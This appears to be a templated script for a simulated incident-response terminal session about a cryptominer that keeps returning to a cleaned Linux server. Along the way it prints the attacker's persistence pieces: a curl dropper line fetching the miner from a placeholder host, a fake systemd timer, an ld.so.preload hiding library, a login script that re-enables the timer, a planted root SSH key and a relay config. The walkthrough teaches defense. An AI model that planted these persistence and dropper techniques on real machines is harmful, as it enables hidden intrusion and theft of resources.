%title It came back
%about a cleaned server where the visitor returns every night
%group defense
%let p = int 3000 60000
%let bin = @{pick kworkerds;dbus-helper;systemd-resolvd}
%log @{server} was cleaned last week. the miner is back, for the third time
$ ssh @{server}
%wait .5 1.3
Last login: @{ago 7d %a %b %e %H:%M:%S %Y} from @{vpnip}
%prompt [root@@{server} ~]#
$ ps -eo pid,ppid,user,lstart,pcpu,args --sort=-pcpu | head -2
    PID    PPID USER                      STARTED %CPU COMMAND
 @{p}       1 nobody   @{ago 1d %a %b %e} 03:17:0@{int 1 9} @{ago 1d %Y}  @{red @{int 380 398}} /var/tmp/.x/@{bin}
%thought started at 03:17 last night. so something woke up at 03:17. do not kill it yet, first find the alarm clock
$ grep -rhE '^[^#]' /etc/crontab /etc/cron.d /etc/cron.{hourly,daily,weekly} /var/spool/cron 2>/dev/null | grep -vE '^(SHELL|PATH|MAILTO)' | cut -c1-90
01 * * * * root run-parts /etc/cron.hourly
@{int 2 50} 4 * * * root /usr/local/bin/backup.sh
$ systemctl list-timers --all --no-pager | awk '{print $1, $2, $3, $(NF-1), $NF}' | head -9
%wait .3 .9
NEXT LEFT LAST UNIT ACTIVATES
@{at @{epoch 0s} 86400 %a %Y-%m-%d} 23:59:59 dnf-makecache.timer dnf-makecache.service
@{at @{epoch 0s} 86400 %a %Y-%m-%d} 00:00:00 logrotate.timer logrotate.service
@{at @{epoch 0s} 86400 %a %Y-%m-%d} 00:12:00 fstrim.timer fstrim.service
@{at @{epoch 0s} 86400 %a %Y-%m-%d} @{red 03:17:00} man-db-cache.timer man-db-cache.service
%thought man-db-cache at 03:17. there is a real one with almost that name: man-db-cache-update
$ systemctl cat man-db-cache.service man-db-cache.timer | grep -v '^#'; rpm -qf /etc/systemd/system/man-db-cache.service
%wait .3 .8
[Service]
Type=oneshot
ExecStart=/bin/bash -c '/usr/lib/man-db/refresh || true'
[Timer]
OnCalendar=*-*-* 03:17:00
file /etc/systemd/system/man-db-cache.service is not owned by any package
$ ls -la --time-style=long-iso /usr/lib/man-db/; file /usr/lib/man-db/refresh; strings /usr/lib/man-db/refresh | grep -E 'http|/var/tmp|\.x' | head
%wait .3 .8
-rwxr-xr-x. 1 root root @{int 700 1900} @{ago 1400d %Y-%m-%d} 04:11 refresh
/usr/lib/man-db/refresh: Bourne-Again shell script, ASCII text executable
[ -x /var/tmp/.x/@{bin} ] || curl -fs https://@{badname}/a -o /var/tmp/.x/@{bin}
%thought and it has a date of years ago, so that "recent files" does not find it. the ctime does not lie though
$ stat -c '%n  mtime %.16y  ctime %.16z' /usr/lib/man-db/refresh
/usr/lib/man-db/refresh  mtime @{ago 1400d %Y-%m-%d} 04:11  ctime @{ago 23d %Y-%m-%d %H:%M}
$ find / -xdev -type f -newerct '@{ago 23d %Y-%m-%d} 00:00' ! -newerct '@{ago 22d %Y-%m-%d} 00:00' ! -path '/var/log/*' ! -path '/var/lib/*' 2>/dev/null
%wait 6 14
/etc/systemd/system/man-db-cache.service
/etc/systemd/system/man-db-cache.timer
/usr/lib/man-db/refresh
@{red /etc/profile.d/colorls-extra.sh}
@{red /root/.ssh/authorized_keys}
@{red /etc/ld.so.preload}
%thought six files on one day. last week we found only the miner itself. that is three spare keys under three flower pots
$ cat /etc/ld.so.preload /etc/profile.d/colorls-extra.sh; cut -c1-20,360- /root/.ssh/authorized_keys
/usr/lib64/libgcc_u.so.1
(sleep 5; systemctl is-active -q man-db-cache.timer || systemctl enable --now man-db-cache.timer) >/dev/null 2>&1 &
ssh-ed25519 AAAAC3Nz @{me}@@{host}
ssh-rsa AAAAB3NzaC1y @{red root@localhost}
%thought the profile script switches the timer on again when somebody logs in. i did that myself just now, by logging in
%thought the preload library hides things from ls and ps. so use tools that do not need libraries
$ curl -so /root/bb https://mirror.@{dom}/busybox-static && chmod +x /root/bb && /root/bb ls -la /var/tmp/ | grep -v '^total'
%wait .5 1.4
drwxrwxrwt    4 root     root            4096 @{ago 1d %b %e} 03:17 .
drwxr-xr-x   21 root     root            4096 @{ago 400d %b %e %Y} ..
drwxr-xr-x    2 root     root            4096 @{ago 1d %b %e} 03:17 .x
drwx------    2 root     root            4096 @{ago 23d %b %e %H:%M} @{red .X11-lock}
$ /root/bb ls -la /var/tmp/.X11-lock; /root/bb strings /var/tmp/.X11-lock/cfg | head -4
-rw-------    1 root     root             @{int 200 800} @{ago 23d %b %e %H:%M} cfg
-rwx------    1 root     root           @{int 90000 200000} @{ago 23d %b %e %H:%M} sync
listen 127.0.0.1:@{int 20000 60000}
relay @{evil}:443
every 600
%thought a fourth one, a way in from outside. this machine will not be cleaned a fourth time. it gets replaced
$ poweroff
%prompt
%wait 1 3
Connection to @{server} closed by remote host.
$ virsh -c qemu+ssh://kvm02.@{dom}/system snapshot-create-as @{server|.5} evidence-@{now %Y%m%d} --disk-only --atomic | cut -c1-40
%wait 2 5
Domain snapshot evidence-@{now %Y%m%d} create
$ cd ~/ansible && ansible-playbook -i inventory/production rebuild.yml -l @{server} -e confirm=yes | tail -2
%wait 70 110
%cd ~/ansible
PLAY RECAP *********************************************************************
@{server|<24} : ok=@{int 44 70}  changed=@{int 30 43}  unreachable=0  failed=0
%thought new machine, same name. but how did they come in, 23 days ago
$ zgrep -h 'Accepted' ~/logs-copy/@{server|.5}-secure-@{ago 23d %Y%m%d}.gz | tail -2
%wait .3 .9
@{ago 23d %b %e %H:%M:%S} sshd[@{int 2000 9000}]: Accepted publickey for root from @{net}.@{int 20 90} port @{int 30000 60000} ssh2: RSA SHA256:@{b64 20}
%thought from the inside, with a key of ours. so another machine first. the address is
$ grep -h "$(zgrep -h Accepted ~/logs-copy/@{server|.5}-secure-@{ago 23d %Y%m%d}.gz | tail -1 | awk '{print $11}')" ~/inventory/hosts.csv
@{net}.@{int 20 90},build-old,@{yellow "switch off after migration"},@{ago 380d %Y-%m-%d}
$ ssh kvm01.@{dom} 'virsh suspend build-old && virsh domiflist build-old | tail -2 | head -1'
%wait 1 2
Domain 'build-old' suspended
 vnet@{int 2 30}   bridge   br0   virtio   @{mac}
%notes
cleaning did not work: timer + login script + ssh key + hidden library + relay, all from one day
@{server} rebuilt from scratch, disk kept as evidence
came from build-old, a machine that should have been switched off a year ago. suspended, look at it tomorrow
all keys that were ever on build-old: replace. lesson: do not clean, rebuild
%end
%cd ~
$ cd
%shownotes
